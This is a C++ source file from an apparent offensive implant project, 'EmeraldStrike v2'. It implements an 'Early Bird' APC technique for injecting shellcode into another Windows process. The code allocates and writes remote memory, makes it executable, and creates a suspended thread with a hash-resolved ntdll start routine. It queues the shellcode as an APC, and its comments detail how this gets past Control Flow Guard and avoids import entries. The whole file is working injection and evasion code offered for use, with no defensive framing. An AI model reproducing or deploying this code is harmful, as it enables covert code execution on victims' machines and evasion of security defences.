// EmeraldStrike v2 — Early Bird APC injection technique (src/evasion/injection_apc.cc)
//
// CFG-SAFE PATTERN — CONTRACT, do not "simplify" back to a shellcode start:
//
//   NEVER pass the shellcode address as the remote thread's start routine.
//   On CFG-enabled hosts (Export Address Filtering / callout validation is
//   on by default for modern Windows), the kernel validates the start
//   routine against the target's CFG bitmap before the thread ever runs.
//   A VirtualAllocEx'd page flipped RW->RX is NOT a valid indirect-call
//   target, so the thread dies instantly with 0xC0000409
//   (STATUS_STACK_BUFFER_OVERRUN / GUARD_ICALL_FLAG_FAILED) — routinely
//   misdiagnosed as a crash or a bad shellcode.
//
//   The Early Bird pattern instead:
//     1. allocate + write + protect the shellcode remote page,
//     2. CreateRemoteThread SUSPENDED with a CFG-VALID start routine —
//        an ntdll export, RtlExitUserThread, resolved by hash (no IAT
//        entry). ntdll exports are legitimate CFG targets, so the kernel
//        check passes and the thread is created parked.
//     3. QueueUserAPC(shellcode, hThread) — the APC (not the start
//        routine) carries the shellcode; APC delivery does not go through
//        the start-routine CFG check.
//     4. ResumeThread — the queued APC (the shellcode) runs first, then
//        RtlExitUserThread tidies up the thread if the shellcode returns.
//
// All remote-process access goes through inst->Win32 resolved pointers
// only (no static imports); ntdll is resolved by hash from inst->Modules.

#include "evasion/injection.h"
#include "common.h"
#include "config.h"

HANDLE inject_apc(PINSTANCE inst, HANDLE hProcess, BYTE* shellcode, DWORD sc_len, DWORD* step) {
    if (step) *step = 21;
    LPVOID remote = inst->Win32.VirtualAllocEx(
        hProcess, NULL, sc_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) return NULL;

    if (step) *step = 22;
    SIZE_T written = 0;
    inst->Win32.WriteProcessMemory(hProcess, remote, shellcode, sc_len, &written);

    if (step) *step = 23;
    DWORD old_protect = 0;
    inst->Win32.VirtualProtectEx(
        hProcess, remote, sc_len, PAGE_EXECUTE_READWRITE, &old_protect);

    if (step) *step = 24;
    // CFG-valid start routine: RtlExitUserThread is an ntdll export — a
    // legitimate indirect-call target under CFG. Resolved by hash so the
    // literal never sits in the binary and no import entry exists.
    PVOID rtl_exit_user_thread = resolve_function(
        inst->Modules.Ntdll, hash_string_djb2(XSTR("RtlExitUserThread")));
    if (!rtl_exit_user_thread) return NULL;

    HANDLE hThread = inst->Win32.CreateRemoteThread(
        hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)rtl_exit_user_thread, NULL,
        CREATE_SUSPENDED, NULL);
    if (!hThread) return NULL;

    if (step) *step = 25;
    // Queue the shellcode as the thread's first APC; ResumeThread kicks the
    // Early Bird: APC (shellcode) executes before the start routine runs.
    inst->Win32.QueueUserAPC((PAPCFUNC)remote, hThread, 0);
    inst->Win32.ResumeThread(hThread);

    return hThread;
}